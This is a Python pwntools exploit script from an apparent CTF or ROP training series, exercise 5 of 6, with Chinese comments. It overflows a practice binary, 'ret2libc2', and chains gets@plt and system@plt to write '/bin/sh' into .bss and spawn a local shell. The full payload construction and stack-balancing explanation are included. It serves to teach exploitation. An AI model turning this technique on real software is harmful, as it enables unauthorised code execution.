#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2libc2.py —— 第 5 题：二进制里没有 "/bin/sh"，自己写一个进去

两步走（一条 ROP 链里完成）：
    1. ret 进 gets@plt，参数是 .bss 里的 buf2 —— 把 "/bin/sh" 写进去
    2. 继续 ret 进 system@plt，参数是 buf2

关键难点 —— "手动 call" 的栈平衡：
    gets 是被 ret 进入的，所以它眼里的布局必须是
        [gets 的返回地址][gets 的参数]
    可 gets 执行完 pop 掉的正是"参数"那一个 dword（gets 是 cdecl，
    由调用者清栈，而这里没有调用者）。于是必须插一条 pop; ret 把
    多余的 dword 弹掉，才能让 system 的 [esp+4] 正好是 buf2。

    实际链路：
      ret -> gets@plt
             pop_gadget      <- gets 的"返回地址"
             &buf2           <- gets 的参数，同时被 gets 当返回地址 pop 掉
      pop_gadget: 弹掉 &buf2 -> ret 到 system@plt
             dummy           <- system 的返回地址
             &buf2           <- system 的参数
"""
import sys
from common_rop import *

banner("[5/6] ret2libc2 —— 用 gets 把 /bin/sh 写进 .bss 再 system")

BIN = target("ret2libc2")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")

print(f"[*] 二进制里有完整的 /bin/sh 字符串 : {find_cstr(elf, b'/bin/sh') is not None}")

system_plt = elf.plt["system"]
gets_plt = elf.plt["gets"]
buf2 = elf.symbols["buf2"]
off = pad(elf, "vuln", "gets")

pop_gadget, pop_desc = first_pop_ret(elf)
print(f"[*] system@plt  = {hx(system_plt)}")
print(f"[*] gets@plt    = {hx(gets_plt)}")
print(f"[*] buf2        = {hx(buf2)}  (.bss，可写可读)")
print(f"[*] 栈平衡 gadget = {pop_desc} @ {hx(pop_gadget) if pop_gadget else 'NOT FOUND'}")
print(f"[*] ebp - s     = {hx(off)}，填充 {off + 4} 字节")

if pop_gadget is None:
    raise SystemExit("[!] 找不到 pop;ret，无法保持栈平衡")

payload = b"A" * (off + 4)
payload += p32(gets_plt)      # 第一次劫持：gets(&buf2)
payload += p32(pop_gadget)    # gets 的返回地址 -> 弹栈
payload += p32(buf2)          # gets 的参数 -> 被 pop_gadget 弹掉
payload += p32(system_plt)    # pop_gadget 的 ret 目标：system
payload += p32(0xDEADBEEF)    # system 的返回地址
payload += p32(buf2)          # system 的参数

print(f"[*] payload 长度 = {len(payload)}")

io = process(BIN)
print(io.recvline().decode(errors="replace").strip())
# 先发 ROP 链（gets 会吃掉其中的第一行，这里用 sendline 后紧接着再发 /bin/sh）
io.send(payload + b"\n")
time.sleep(0.2)
io.sendline(b"/bin/sh")        # 这一行被第一段 gets 读进 buf2
time.sleep(0.3)
io.sendline(b"echo === PWNED ===; id; pwd")
time.sleep(0.5)
print(io.recvrepeat(2.0).decode("utf-8", "replace"))

interactive_or_exit(io, sys.argv)
